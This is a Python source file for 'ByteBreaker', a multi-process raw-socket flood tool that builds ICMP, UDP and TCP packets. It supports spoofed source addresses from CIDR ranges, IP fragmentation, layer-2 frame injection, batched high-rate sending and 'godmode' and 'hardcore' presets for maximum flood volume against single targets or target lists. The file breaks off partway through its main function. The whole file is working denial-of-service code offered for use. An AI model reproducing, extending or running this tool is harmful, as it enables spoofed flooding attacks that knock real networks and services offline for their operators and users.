#!/usr/bin/python3
# -*- coding: utf-8 -*-
# =====================================================================
#  ByteBreaker  —  CLI ONLY
#  Bano Seraf CLI Engine  ·  GODMODE EDITION
#  Author : 34zY
# =====================================================================
import os, sys, time, socket, struct, signal, re, pathlib, threading
import subprocess, multiprocessing as mp
import argparse, random, ctypes, ctypes.util, errno

IS_NT    = os.name == 'nt'
IS_LINUX = sys.platform.startswith('linux')
PY_HAS_AF_PACKET = hasattr(socket, 'AF_PACKET')

if IS_NT:
    try:
        ctypes.windll.kernel32.SetConsoleMode(
            ctypes.windll.kernel32.GetStdHandle(-11), 7)
    except Exception:
        pass

if sys.version_info >= (3, 7):
    try:
        sys.stdout.reconfigure(encoding='utf-8', errors='replace')
        sys.stderr.reconfigure(encoding='utf-8', errors='replace')
    except Exception:
        pass

MAX_THREADS     = 20000
MAX_PROCS       = 64
MAX_TARGETS     = 1000
MAX_FILE_SIZE   = 10 * 1024 * 1024
MIN_PACKET_SIZE = 8
MAX_PACKET_SIZE = 65507
DEFAULT_SIZE    = 1472
DEFAULT_PORT    = 80
DEFAULT_BATCH   = 64
MAX_BATCH       = 1024
STATS_INTERVAL  = 1.0
ALLOWED_EXTS    = ['.txt', '.list', '.conf']
SO_BINDTODEVICE = 25
SO_SNDBUFFORCE  = 32
SO_MARK         = 36
MSG_DONTWAIT    = 0x40
SIOCGIFHWADDR   = 0x8927

TCP_FIN, TCP_SYN, TCP_RST, TCP_PSH = 0x001, 0x002, 0x004, 0x008
TCP_ACK, TCP_URG, TCP_ECE, TCP_CWR = 0x010, 0x020, 0x040, 0x080
PROTO_NUM = {'icmp': 1, 'tcp': 6, 'udp': 17}
TCP_OPTS = b'\x02\x04\x05\xb4\x04\x02\x01\x03\x03\x07'   # MSS 1460, SACK, WS 7


class style():
    RED = '\033[31m'; GREEN = '\033[32m'; YELLOW = '\033[33m'
    BLUE = '\033[34m'; MAGENTA = '\033[35m'; CYAN = '\033[36m'
    WHITE = '\033[37m'; RESET = '\033[0m'; BOLD = '\033[1m'


def banner():
    print(style.BOLD + style.CYAN + r'''
  ____       _                       ____
 | __ ) ___ | |__   ___ _ __ _ __ _| __ ) _ __ ___  ___ _ __  ___
 |  _ \/ _ \| '_ \ / _ \ '__| '__| |  _ \| '__/ _ \/ _ \ '_ \/ __|
 | |_) | (_) | | | |  __/ |  | |  | |_) | | | (_) |  __/ | | \__ \
 |____/ \___/|_| |_|\___|_|  |_|  |____/|_|  \___/\___|_| |_|___/
    ''' + style.RESET + style.MAGENTA + r'''
    [ BANO SERAF CLI  ·  GODMODE ENGINE ]
    ''' + style.RESET + style.WHITE + r'''
-------------------------------------------------------------------
  ByteBreaker | RAW MULTI-PROC FLOODER | Github: http://github.com/34zY
-------------------------------------------------------------------''' + style.RESET)


# ------------------------------ ctypes ------------------------------
class _iovec(ctypes.Structure):
    _fields_ = [('iov_base', ctypes.c_void_p), ('iov_len', ctypes.c_size_t)]


class _msghdr(ctypes.Structure):
    _fields_ = [
        ('msg_name', ctypes.c_void_p), ('msg_namelen', ctypes.c_uint32),
        ('_p0', ctypes.c_uint32), ('msg_iov', ctypes.POINTER(_iovec)),
        ('msg_iovlen', ctypes.c_size_t), ('msg_control', ctypes.c_void_p),
        ('msg_controllen', ctypes.c_size_t), ('msg_flags', ctypes.c_int),
        ('_p1', ctypes.c_uint32),
    ]


class _mmsghdr(ctypes.Structure):
    _fields_ = [('msg_hdr', _msghdr), ('msg_len', ctypes.c_uint32),
                ('_p2', ctypes.c_uint32)]


def _load_sendmmsg():
    if not IS_LINUX or ctypes.sizeof(ctypes.c_void_p) != 8:
        return None
    try:
        lib = ctypes.CDLL(ctypes.util.find_library('c') or 'libc.so.6',
                          use_errno=True)
        fn = lib.sendmmsg
        fn.argtypes = [ctypes.c_int, ctypes.POINTER(_mmsghdr),
                       ctypes.c_uint, ctypes.c_int]
        fn.restype = ctypes.c_int
        return fn
    except Exception:
        return None


SENDMMSG = _load_sendmmsg()


# --------------------------- checksums ------------------------------
def _fold(s):
    while s >> 16:
        s = (s & 0xFFFF) + (s >> 16)
    return ~s & 0xFFFF


def _sum_words(b):
    n = len(b) >> 1
    return sum(struct.unpack('!%dH' % n, b[:n * 2])) if n else 0


# --------------------------- validation -----------------------------
def validate_ip(ip):
    if not ip or not isinstance(ip, str):
        return False
    ip = ip.strip()
    if len(ip) > 45:
        return False
    for c in ';&|`$()<>\\\n\r\t"\'{}':
        if c in ip:
            return False
    try:
        socket.inet_pton(socket.AF_INET, ip)
        return True
    except OSError:
        return False


def resolve_target(t):
    if not t:
        return None
    t = t.strip()
    if validate_ip(t):
        return t
    if len(t) > 253 or not re.match(r'^[A-Za-z0-9._-]+$', t):
        return None
    try:
        return socket.gethostbyname(t)
    except (socket.gaierror, OSError):
        return None


def validate_int(s, lo, hi):
    if s is None:
        return None
    s = str(s).strip()
    if not re.match(r'^\d+$', s):
        return None
    v = int(s)
    return v if lo <= v <= hi else None


def validate_file_path(p):
    if not p:
        return None
    try:
        path = pathlib.Path(p.strip()).resolve()
    except (OSError, RuntimeError, ValueError):
        return None
    if not path.is_file() or path.stat().st_size > MAX_FILE_SIZE:
        return None
    return str(path)


def read_target_file(path):
    with open(path, 'r', encoding='utf-8', errors='ignore') as f:
        raw = f.read(MAX_FILE_SIZE)
    out = []
    for line in raw.splitlines():
        line = line.strip()
        if not line or line.startswith('#'):
            continue
        ip = resolve_target(line)
        if ip and ip not in out:
            out.append(ip)
        if len(out) >= MAX_TARGETS:
            break
    return out


# ---------------------------- src pool ------------------------------
def expand_cidr(spec):
    if '/' not in spec:
        return [socket.inet_aton(spec)] if validate_ip(spec) else []
    net, _, bits = spec.partition('/')
    if not validate_ip(net):
        return []
    try:
        bits = int(bits)
    except ValueError:
        return []
    if not 0 <= bits <= 32:
        return []
    base = struct.unpack('!I', socket.inet_aton(net))[0]
    mask = (0xFFFFFFFF << (32 - bits)) & 0xFFFFFFFF if bits else 0
    start = base & mask
    count = min(1 << (32 - bits), 65536)
    return [struct.pack('!I', (start + i) & 0xFFFFFFFF) for i in range(count)]


def load_src_pool(src_range, src_file):
    out = []
    for spec in src_range or []:
        out.extend(expand_cidr(spec))
    if src_file:
        try:
            with open(src_file, 'r', encoding='utf-8', errors='ignore') as f:
                for line in f.read(MAX_FILE_SIZE).splitlines():
                    line = line.strip()
                    if line and not line.startswith('#'):
                        out.extend(expand_cidr(line))
        except OSError:
            pass
    if len(out) > (1 << 18):
        out = random.sample(out, 1 << 18)
    random.shuffle(out)
    return out


# ------------------------- socket helpers ---------------------------
def _local_ip_for(dst):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect((dst, 9))
        return s.getsockname()[0]
    except OSError:
        return '0.0.0.0'
    finally:
        s.close()


def _iface_mac(ifname):
    try:
        import fcntl
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            info = fcntl.ioctl(s.fileno(), SIOCGIFHWADDR,
                               struct.pack('256s', ifname[:15].encode()))
            return info[18:24]
        finally:
            s.close()
    except Exception:
        return None


def _read_arp(ip):
    try:
        with open('/proc/net/arp') as f:
            for line in f.readlines()[1:]:
                p = line.split()
                if p and p[0] == ip and p[3] != '00:00:00:00:00:00':
                    return bytes(int(x, 16) for x in p[3].split(':'))
    except OSError:
        pass
    return None


def _gateway(ifname):
    try:
        with open('/proc/net/route') as f:
            for line in f.readlines()[1:]:
                p = line.split()
                if len(p) > 2 and p[0] == ifname and p[1] == '00000000':
                    return socket.inet_ntoa(struct.pack('<I', int(p[2], 16)))
    except OSError:
        pass
    return None


def resolve_mac(ifname, dst):
    mac = _read_arp(dst)
    if mac:
        return mac
    gw = _gateway(ifname)
    if gw:
        mac = _read_arp(gw)
        if mac:
            return mac
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.sendto(b'\0', (dst, 9))
    except OSError:
        pass
    finally:
        s.close()
    time.sleep(0.4)
    return _read_arp(dst) or (_read_arp(gw) if gw else None)


def _tune_sock(s, cfg):
    if cfg['sndbuf']:
        for opt in (SO_SNDBUFFORCE if IS_LINUX else None, socket.SO_SNDBUF):
            if opt is None:
                continue
            try:
                s.setsockopt(socket.SOL_SOCKET, opt, cfg['sndbuf'])
                break
            except OSError:
                continue
    if cfg['iface'] and not IS_NT and not cfg['l2ok']:
        try:
            s.setsockopt(socket.SOL_SOCKET, SO_BINDTODEVICE,
                         cfg['iface'].encode())
        except OSError:
            pass
    if cfg['mark'] and IS_LINUX:
        try:
            s.setsockopt(socket.SOL_SOCKET, SO_MARK, cfg['mark'])
        except OSError:
            pass


def make_sock(cfg, dst):
    """Returns (socket, ok). In l2 mode ONLY l2 is attempted (base offset is
    baked into the frames, a raw socket would need a different layout)."""
    if cfg['l2ok']:
        try:
            s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
            s.bind((cfg['iface'], 0))          # bind is enough, no connect
            _tune_sock(s, cfg)
            return s
        except OSError:
            return None
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_RAW,
                          PROTO_NUM[cfg['mix'][0]])
        if not cfg['no_hdrincl']:
            s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
        _tune_sock(s, cfg)
        s.connect((dst, 0))
        return s
    except OSError:
        return None


# ---------------------------- frames --------------------------------
def _l4(kind, l4len, port, flags, topts):
    b = bytearray(l4len)
    if kind == 'icmp':
        b[0] = 8
        b[8:] = os.urandom(max(0, l4len - 8))
        return b, {'csum': 2, 'id2': 4, 'seq2': 6}, _sum_words(bytes(b))
    if kind == 'udp':
        b[2:4] = struct.pack('!H', port)
        b[4:6] = struct.pack('!H', l4len)
        b[8:] = os.urandom(max(0, l4len - 8))
        return b, {'csum': 6, 'sport': 0}, _sum_words(bytes(b))
    b[2:4] = struct.pack('!H', port)
    doff = 5 + (len(topts) // 4)
    b[12] = (doff << 4) | ((flags >> 8) & 0x0F)
    b[13] = flags & 0xFF
    b[14:16] = struct.pack('!H', 0xFFFF)
    if topts:
        b[20:20 + len(topts)] = topts
    b[20 + len(topts):] = os.urandom(max(0, l4len - 20 - len(topts)))
    return b, {'csum': 16, 'sport': 0, 'seq4': 4}, _sum_words(bytes(b))


def build_slot(cfg, dst, kind, l4len, frag_i, nfrag, base, l2hdr):
    topts = cfg['topts'] if kind == 'tcp' else b''
    l4, off, l4static = _l4(kind, l4len, cfg['port'], cfg['flags'], topts)
    if kind != 'icmp':
        l4static += _sum_words(struct.pack('!4sBBH', dst, 0, PROTO_NUM[kind], l4len))

    frag = 0
    if nfrag > 1:
        if frag_i < nfrag - 1:
            frag = 0x2000                       # MF
        frag |= (frag_i * l4len) // 8

    tot = 20 + l4len
    ip = bytearray(struct.pack('!BBHHHBBH4s4s', 0x45, cfg['tos'], tot, 0,
                               frag, cfg['ttl'], PROTO_NUM[kind], 0,
                               b'\0\0\0\0', dst))
    ips = _sum_words(bytes(ip))

    buf = bytearray(base + 20 + l4len)
    if base:
        buf[:base] = l2hdr
    buf[base:base + 20] = ip
    buf[base + 20:] = l4

    lay = {k: base + 20 + v for k, v in off.items()}
    lay['ip_id'] = base + 4
    lay['ip_csum'] = base + 10
    lay['ip_src'] = base + 12
    return {'buf': buf, 'lay': lay, 'ips': ips, 'l4s': l4static,
            'len': len(buf), 'kind': kind}


def build_slots(cfg, dst, nslots):
    base = 14 if cfg['l2ok'] else 0
    l2hdr = (cfg['mac'] + cfg['src_mac'] + b'\x08\x00') if base else b''
    nfrag = cfg['nfrag']
    kinds = cfg['mix']
    slots = []
    for i in range(nslots):
        dg, frag_i = divmod(i, nfrag)            # datagram / fragment index
        kind = kinds[dg % len(kinds)]
        slots.append(build_slot(cfg, dst, kind, cfg['sizes'][kind],
                                frag_i, nfrag, base, l2hdr))
    return slots


# ------------------------------ sender ------------------------------
def _hot(sock, ctx, stop, batch, flush):
    bufs, lay, ips, l4s, srcs = (ctx['bufs'], ctx['lay'], ctx['ips'],
                                 ctx['l4s'], ctx['srcs'])
    msgs, lens = ctx['msgs'], ctx['lens']
    spoof, nfrag, csum_on = ctx['spoof'], ctx['nfrag'], ctx['csum_on']
    sendmmsg, fd, pack = ctx['sendmmsg'], sock.fileno(), struct.pack_into
    pps = ctx['pps']
    ns = len(srcs)
    ipid = random.getrandbits(16)
    si = random.randrange(ns) if ns else 0
    sport = random.getrandbits(16)
    seq = random.getrandbits(32)
    sent = last = 0
    t0 = time.monotonic()
    steps = range(batch)

    while not stop.is_set():
        for i in steps:
            b = bufs[i]; o = lay[i]
            if nfrag == 1 or i % nfrag == 0:
                ipid = (ipid + 1) & 0xFFFF
            if spoof:
                si += 1
                if si >= ns:
                    si = 0
                s = srcs[si]
                pack('!4s', b, o['ip_src'], s)
                s1 = (s[0] << 8) | s[1]
                s2 = (s[2] << 8) | s[3]
            else:
                s1 = ctx['s1']; s2 = ctx['s2']
            pack('!H', b, o['ip_id'], ipid)
            pack('!H', b, o['ip_csum'], _fold(ips[i] + ipid + s1 + s2))
            if 'sport' in o:
                sport = (sport + 0x1F) & 0xFFFF
                pack('!H', b, o['sport'], sport)
            if 'seq4' in o:
                seq = (seq + 0x7A69) & 0xFFFFFFFF
                pack('!I', b, o['seq4'], seq)
                if csum_on:
                    pack('!H', b, o['csum'],
                         _fold(l4s[i] + s1 + s2 + sport +
                               (seq >> 16) + (seq & 0xFFFF)) or 0xFFFF)
            elif 'id2' in o:
                pack('!H', b, o['id2'], sport & 0xFFFF)
                pack('!H', b, o['seq2'], seq & 0xFFFF)
                pack('!H', b, o['csum'],
                     _fold(l4s[i] + (sport & 0xFFFF) + (seq & 0xFFFF)) or 0xFFFF)
            elif csum_on:
                pack('!H', b, o['csum'],
                     _fold(l4s[i] + s1 + s2 + sport) or 0xFFFF)

        if sendmmsg:
            for i in steps:
                msgs[i].msg_len = lens[i]
            r = sendmmsg(fd, msgs, batch, MSG_DONTWAIT)
        else:
            r = 0
            for i in steps:
                try:
                    r += sock.send(bufs[i])
                except OSError as e:
                    if e.errno in (errno.EAGAIN, errno.ENOBUFS):
                        break
                    raise

        if r > 0:
            sent += r
            if sent - last >= 256:
                flush(sent - last); last = sent
            if pps:
                drift = sent / pps - (time.monotonic() - t0)
                if drift > 0:
                    time.sleep(drift)
        elif r < 0:
            e = ctypes.get_errno()
            if e in (errno.EBADF, errno.ENOTSOCK):
                raise OSError(e, 'dead')
            time.sleep(0.0004)
        else:
            time.sleep(0.0004)
    flush(sent - last)


# ---------------------------- worker --------------------------------
def worker_main(cfg, stop_mp, shared, widx):
    stop = threading.Event()
    tids = cfg['threads'] * len(cfg['targets'])
    base_slot = widx * tids

    def watch():
        while not stop_mp.is_set():
            time.sleep(0.2)
        stop.set()

    threading.Thread(target=watch, daemon=True).start()

    if cfg['pin'] and hasattr(os, 'sched_setaffinity'):
        try:
            os.sched_setaffinity(0, {widx % (os.cpu_count() or 1)})
        except OSError:
            pass
    if cfg['nice']:
        try:
            os.nice(cfg['nice'])
        except OSError:
            pass

    threads = []
    for ti, ip in enumerate(cfg['targets']):
        for k in range(cfg['threads']):
            tid = base_slot + ti * cfg['threads'] + k
            t = threading.Thread(target=_worker_thread,
                                 args=(cfg, ip, stop, shared, tid), daemon=True)
            threads.append(t)
            t.start()
    for t in threads:
        t.join()


def _worker_thread(cfg, ip, stop, shared, tid):
    s = make_sock(cfg, ip)
    if s is None:
        _ping_fallback(cfg, ip, stop, shared, tid)
        return

    batch = cfg['batch']
    slots = build_slots(cfg, ip, batch)
    bufs = [sl['buf'] for sl in slots]
    views = [(ctypes.c_char * len(b)).from_buffer(b) for b in bufs]

    iovs = (_iovec * batch)()
    msgs = (_mmsghdr * batch)()
    for i in range(batch):
        iovs[i].iov_base = ctypes.addressof(views[i])
        iovs[i].iov_len = slots[i]['len']
        msgs[i].msg_hdr.msg_iov = ctypes.cast(
            ctypes.byref(iovs) + i * ctypes.sizeof(_iovec),
            ctypes.POINTER(_iovec))
        msgs[i].msg_hdr.msg_iovlen = 1
        msgs[i].msg_len = slots[i]['len']

    srcs = cfg['srcs']
    if srcs:
        s1 = (srcs[0][0] << 8) | srcs[0][1]
        s2 = (srcs[0][2] << 8) | srcs[0][3]
    else:
        loc = socket.inet_aton(_local_ip_for(ip))
        s1 = (loc[0] << 8) | loc[1]
        s2 = (loc[2] << 8) | loc[3]
        for sl, b in zip(slots, bufs):
            b[sl['lay']['ip_src']:sl['lay']['ip_src'] + 4] = loc

    ctx = {'bufs': bufs, 'lay': [sl['lay'] for sl in slots],
           'ips': [sl['ips'] for sl in slots],
           'l4s': [sl['l4s'] for sl in slots],
           'lens': [sl['len'] for sl in slots], 'msgs': msgs,
           'srcs': srcs, 'spoof': bool(srcs), 'nfrag': cfg['nfrag'],
           'csum_on': cfg['csum'], 'sendmmsg': SENDMMSG,
           'pps': cfg['pps_per_thread'], 's1': s1, 's2': s2}

    if cfg['verbose'] and tid % cfg['threads'] == 0:
        _dump(bufs[0], ip, 'ICMP' if slots[0]['kind'] == 'icmp' else slots[0]['kind'].upper())

    def flush(n):
        shared[tid] = shared[tid] + n

    while not stop.is_set():
        try:
            _hot(s, ctx, stop, batch, flush)
        except OSError:
            try:
                s.close()
            except OSError:
                pass
            time.sleep(0.01)
            s = make_sock(cfg, ip)
            if s is None:
                time.sleep(0.25)
    try:
        s.close()
    except OSError:
        pass


def _ping_fallback(cfg, ip, stop, shared, tid):
    size = cfg['sizes'][cfg['mix'][0]]
    while not stop.is_set():
        cmd = (["ping", "-n", "200", "-l", str(size), "-w", "1000", ip]
               if IS_NT else
               ["ping", "-f", "-s", str(size), "-c", "200", "-i", "0.2", ip])
        try:
            p = subprocess.Popen(cmd, stdout=subprocess.DEVNULL,
                                 stderr=subprocess.DEVNULL, close_fds=True)
        except (OSError, subprocess.SubprocessError):
            time.sleep(0.25)
            continue
        while not stop.is_set() and p.poll() is None:
            time.sleep(0.05)
        try:
            p.terminate(); p.wait(timeout=1)
        except (subprocess.TimeoutExpired, OSError):
            try:
                p.kill()
            except OSError:
                pass
        shared[tid] = shared[tid] + 200


def _dump(buf, ip, kind):
    print(style.CYAN + "\n[*] Sample frame -> %s (%s, %d bytes)"
          % (ip, kind, len(buf)) + style.RESET)
    for off in range(0, min(len(buf), 64), 16):
        chunk = buf[off:off + 16]
        print("    %04x  %-47s  %s" % (
            off, ' '.join('%02x' % x for x in chunk),
            ''.join(chr(x) if 32 <= x < 127 else '.' for x in chunk)))


# ---------------------------- selftest ------------------------------
def selftest():
    """Verify IP + transport checksums against a full recomputation."""
    print(style.CYAN + "[*] Running checksum self-test..." + style.RESET)
    cfg = {'topts': TCP_OPTS, 'port': 1234, 'flags': TCP_SYN, 'tos': 0,
           'ttl': 64, 'l2ok': False}
    dst = socket.inet_aton('203.0.113.7')
    src = socket.inet_aton('198.51.100.9')
    fails = 0
    for kind in ('icmp', 'udp', 'tcp'):
        sl = build_slot(cfg, dst, kind, 64, 0, 1, 0, b'')
        b = sl['buf']
        o = sl['lay']
        ipid = 0x1234
        s1 = (src[0] << 8) | src[1]
        s2 = (src[2] << 8) | src[3]
        b[o['ip_src']:o['ip_src'] + 4] = src
        struct.pack_into('!H', b, o['ip_id'], ipid)
        struct.pack_into('!H', b, o['ip_csum'],
                         _fold(sl['ips'] + ipid + s1 + s2))
        if kind == 'tcp':
            struct.pack_into('!H', b, o['csum'],
                             _fold(sl['l4s'] + s1 + s2) or 0xFFFF)
        elif kind == 'udp':
            struct.pack_into('!H', b, o['csum'],
                             _fold(sl['l4s'] + s1 + s2) or 0xFFFF)
        else:
            struct.pack_into('!H', b, o['csum'], _fold(sl['l4s']) or 0xFFFF)

        ok_ip = _fold(_sum_words(bytes(b[:20]))) == 0
        ok_l4 = _fold(_sum_words(bytes(b[20:]))) == 0
        print("    %-4s  ip=%s  l4=%s" % (kind, "OK" if ok_ip else "BAD",
                                          "OK" if ok_l4 else "BAD"))
        fails += (not ok_ip) + (not ok_l4)
    if fails:
        print(style.RED + "[!] %d checksum(s) wrong" % fails + style.RESET)
        return 1
    print(style.GREEN + "[+] All checksums correct" + style.RESET)
    return 0


# ---------------------------- argparse ------------------------------
def build_parser():
    p = argparse.ArgumentParser(prog='ByteBreaker', add_help=False,
                                formatter_class=argparse.RawTextHelpFormatter,
                                description='ByteBreaker - raw multi-process '
                                            'ICMP/UDP/TCP flood engine')
    g = p.add_mutually_exclusive_group()
    g.add_argument('-i', metavar='TARGET')
    g.add_argument('-l', metavar='FILE')
    p.add_argument('-t', '--threads', default='500')
    p.add_argument('-P', '--procs', default='0')
    p.add_argument('-s', '--size', default=str(DEFAULT_SIZE))
    p.add_argument('-r', '--rate', default='0')
    p.add_argument('-d', '--duration', default='0')
    p.add_argument('-p', '--port', default=str(DEFAULT_PORT))
    p.add_argument('--udp', action='store_true')
    p.add_argument('--tcp', action='store_true')
    p.add_argument('--syn', action='store_true')
    p.add_argument('--ack', action='store_true')
    p.add_argument('--psh', action='store_true')
    p.add_argument('--rst', action='store_true')
    p.add_argument('--fin', action='store_true')
    p.add_argument('--xmas', action='store_true')
    p.add_argument('--null', action='store_true')
    p.add_argument('--tcp-opts', action='store_true')
    p.add_argument('--mix', default='')
    p.add_argument('--frag', default='1')
    p.add_argument('--jumbo', action='store_true')
    p.add_argument('--ttl', default='64')
    p.add_argument('--ttl-jitter', default='0')
    p.add_argument('--tos', default='0')
    p.add_argument('--window', default='65535')
    p.add_argument('--spoof', action='store_true')
    p.add_argument('--src-range', action='append')
    p.add_argument('--src-file')
    p.add_argument('--l2', action='store_true')
    p.add_argument('--iface')
    p.add_argument('--mark', default='0')
    p.add_argument('--no-hdrincl', action='store_true')
    p.add_argument('--batch', default=str(DEFAULT_BATCH))
    p.add_argument('--pool', default='512')
    p.add_argument('--sndbuf', default='0')
    p.add_argument('--pin', action='store_true')
    p.add_argument('--nice', default='0')
    p.add_argument('--no-respawn', action='store_true')
    p.add_argument('--no-checksum', action='store_true')
    p.add_argument('--hardcore', action='store_true')
    p.add_argument('--godmode', action='store_true')
    p.add_argument('--auto', action='store_true')
    p.add_argument('--bench', action='store_true')
    p.add_argument('--selftest', action='store_true')
    p.add_argument('--dry-run', action='store_true')
    p.add_argument('--stats-json', action='store_true')
    p.add_argument('--log')
    p.add_argument('-v', '--verbose', action='store_true')
    p.add_argument('-h', '--help', action='store_true')
    return p


def parse(argv):
    a = build_parser().parse_args(argv)

    threads = validate_int(a.threads, 1, MAX_THREADS)
    procs   = validate_int(a.procs, 0, MAX_PROCS)
    size    = validate_int(a.size, MIN_PACKET_SIZE, MAX_PACKET_SIZE)
    rate    = validate_int(a.rate, 0, 5000000)
    dur     = validate_int(a.duration, 0, 86400)
    port    = validate_int(a.port, 1, 65535)
    batch   = validate_int(a.batch, 1, MAX_BATCH)
    pool    = validate_int(a.pool, 8, 65536)
    sndbuf  = validate_int(a.sndbuf, 0, 1 << 30)
    ttl     = validate_int(a.ttl, 1, 255)
    jitter  = validate_int(a.ttl_jitter, 0, 64)
    tos     = validate_int(a.tos, 0, 255)
    window  = validate_int(a.window, 1, 65535)
    nfrag   = validate_int(a.frag, 1, 64)
    nice    = validate_int(a.nice.replace('-', ''), 0, 20)
    mark    = validate_int(a.mark, 0, 0xFFFFFFFF)

    for name, v in (('threads', threads), ('procs', procs), ('size', size),
                    ('rate', rate), ('duration', dur), ('port', port),
                    ('batch', batch), ('pool', pool), ('sndbuf', sndbuf),
                    ('ttl', ttl), ('ttl-jitter', jitter), ('tos', tos),
                    ('window', window), ('frag', nfrag), ('nice', nice),
                    ('mark', mark)):
        if v is None:
            print(style.RED + "[!]" + style.RESET + " bad --%s" % name)
            return None
    if a.nice.startswith('-'):
        nice = -nice

    flags = 0
    for attr, bit in (('syn', TCP_SYN), ('ack', TCP_ACK), ('psh', TCP_PSH),
                      ('rst', TCP_RST), ('fin', TCP_FIN), ('urg', TCP_URG)):
        if getattr(a, attr, False):
            flags |= bit
    if a.xmas:
        flags |= TCP_FIN | TCP_PSH | TCP_URG
    if a.null:
        flags = 0
    if a.tcp and not flags and not a.null:
        flags = TCP_SYN

    if a.jumbo:
        size = MAX_PACKET_SIZE
    if a.godmode:
        a.l2 = True; a.spoof = True; a.pin = True; a.auto = True
        a.mix = 'syn:40,udp:30,icmp:30'
        size = MAX_PACKET_SIZE; batch = 512; nfrag = max(nfrag, 2)
    if a.hardcore:
        a.udp = True; a.pin = True
        size = MAX_PACKET_SIZE; threads = 200
        procs = min(os.cpu_count() or 1, MAX_PROCS)

    # ---- vector list ----
    if a.mix:
        mix = []
        for part in a.mix.split(','):
            name, _, w = part.partition(':')
            name = name.strip().lower()
            if name not in PROTO_NUM:
                print(style.RED + "[!]" + style.RESET + " bad --mix: %s" % name)
                return None
            mix.extend([name] * max(1, min(validate_int(w, 1, 100) or 1, 100)))
    elif a.tcp:
        mix = ['tcp']
    elif a.udp:
        mix = ['udp']
    else:
        mix = ['icmp']

    topts = TCP_OPTS if a.tcp_opts else b''
    sizes = {}
    for k in set(mix):
        n = size
        if k == 'tcp':
            n = max(n, 20 + len(topts))
        else:
            n = max(n, MIN_PACKET_SIZE)
        if nfrag > 1:
            n = ((n + 7) // 8) * 8          # fragment offset must align to 8
        sizes[k] = min(n, MAX_PACKET_SIZE)
    if nfrag > 1:
        common = max(sizes.values())
        sizes = {k: common for k in sizes}
        if common * nfrag + 20 > 65535:
            print(style.RED + "[!]" + style.RESET +
                  " frag x size exceeds 65535"); return None

    if a.no_hdrincl and len(set(mix)) > 1:
        print(style.RED + "[!]" + style.RESET +
              " --no-hdrincl needs a single vector"); return None
    if a.l2 and not a.iface:
        print(style.RED + "[!]" + style.RESET + " --l2 needs --iface")
        return None

    procs = procs or min(os.cpu_count() or 1, 16)

    # ---- targets ----
    if a.bench:
        targets = ['127.0.0.1']
        if not dur:
            dur = 5
    elif a.i:
        ip = resolve_target(a.i)
        if not ip:
            print(style.RED + "[!]" + style.RESET + " cannot resolve %s" % a.i)
            return None
        targets = [ip]
    elif a.l:
        fp = validate_file_path(a.l)
        if not fp:
            print(style.RED + "[!]" + style.RESET + " bad file"); return None
        targets = read_target_file(fp)
        if not targets:
            print(style.RED + "[!]" + style.RESET + " no targets"); return None
    else:
        print(style.RED + "[!]" + style.RESET + " need -i, -l or --bench")
        return None

    total_threads = threads * procs * len(targets)
    pps_per_thread = int(rate / total_threads) if rate and total_threads else 0

    cfg = dict(targets=targets, threads=threads, procs=procs, mix=mix,
               sizes=sizes, size=size, pps=rate, pps_per_thread=pps_per_thread,
               duration=dur, port=port, flags=flags, topts=topts,
               nfrag=nfrag, batch=batch, pool=min(pool, batch),
               sndbuf=sndbuf or (8 << 20), ttl=ttl, jitter=jitter, tos=tos,
               window=window, nice=nice, mark=mark, iface=a.iface,
               pin=a.pin, respawn=not a.no_respawn,
               no_hdrincl=a.no_hdrincl, csum=not a.no_checksum,
               spoof=a.spoof, src_range=a.src_range, src_file=a.src_file,
               l2ok=False, verbose=a.verbose, log=a.log,
               stats_json=a.stats_json, dry=a.dry_run, mode='auto',
               mac=None, src_mac=None, srcs=[])

    # ---- l2 probe ----
    if a.l2:
        if not IS_LINUX or not PY_HAS_AF_PACKET:
            print(style.YELLOW + "[!]" + style.RESET +
                  " AF_PACKET unavailable, falling back"); 
        else:
            try:
                t = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
                t.bind((a.iface, 0)); t.close()
                mac = resolve_mac(a.iface, targets[0])
                smac = _iface_mac(a.iface)
                if mac and smac:
                    cfg.update(l2ok=True, mode='l2', mac=mac, src_mac=smac)
                else:
                    print(style.YELLOW + "[!]" + style.RESET +
                          " MAC unresolved, falling back")
            except OSError as e:
                print(style.YELLOW + "[!]" + style.RESET +
                      " l2 probe failed (%s), falling back" % e)

    # ---- spoof pool ----
    if a.spoof:
        cfg['srcs'] = load_src_pool(a.src_range, a.src_file)
        if not cfg['srcs']:
            cfg['srcs'] = [socket.inet_aton(_local_ip_for(targets[0]))]

    return cfg


# ------------------------------- main -------------------------------
def human(n):
    for u in ('', 'K', 'M', 'G'):
        if n < 1000:
            return "%.1f%s" % (n, u)
        n /= 1000.0
    return "%.1fT" % n


def main():
    if '-h' in sys.argv or '--help' in sys.argv or len(sys.argv) == 1:
        banner(); build_parser().print_help(); return

    if '--selftest' in sys.argv:
        sys.exit(selftest())

    cfg = parse(sys.argv[1:])
    if cfg is None:
        print(style.RED + "[!]" + style.RESET + " invalid arguments. Use -h.\n")
        return

    banner()
    tw = len(cfg['targets']) * cfg['procs'] * cfg['threads']
    mode = ('L2' if cfg['l2ok'] else
            'RAW-PING-FALLBACK' if cfg['no_hdrincl'] else 'RAW')
    print(style.YELLOW + "[?]" + style.RESET +
          " mode=%s mix=%s targets=%d procs=%d threads=%d workers=%d "
          "size=%d frag=%d batch=%d spoof=%s"
          % (mode, '+'.join(sorted(set(cfg['mix']))), len(cfg['targets']),
             cfg['procs'], cfg['threads'], tw, cfg['size'], cfg['nfrag'],
             cfg['batch'], 'yes(%d src)' % len(cfg['srcs']) if cfg['srcs'] else 'no'))

    if cfg['dry']:
        for k, v in sorted(cfg.items()):
            if k in ('srcs', 'targets'):
                print("    %-14s %s" % (k, len(v)))
            else:
                print("    %-14s %s" % (k, v))
        return

    if tw > 5000:
        if input(style.YELLOW + "[?]" + style.RESET +
                 " %d workers. Continue? (y/n): " % tw).lower() != 'y':
            return

    logf = None
    if cfg['log']:
        try:
            logf = open(cfg['log'], 'w', buffering=1)
            logf.write("timestamp,target,pps,mbps\n")
        except OSError as e:
            print(style.RED + "[!]" + style.RESET + " log: %s" % e)

    nslots = cfg['procs'] * cfg['threads'] * len(cfg['targets'])
    shared = mp.Array('Q', nslots)
    stop = mp.Event()
    procs = []
    shutting = [False]
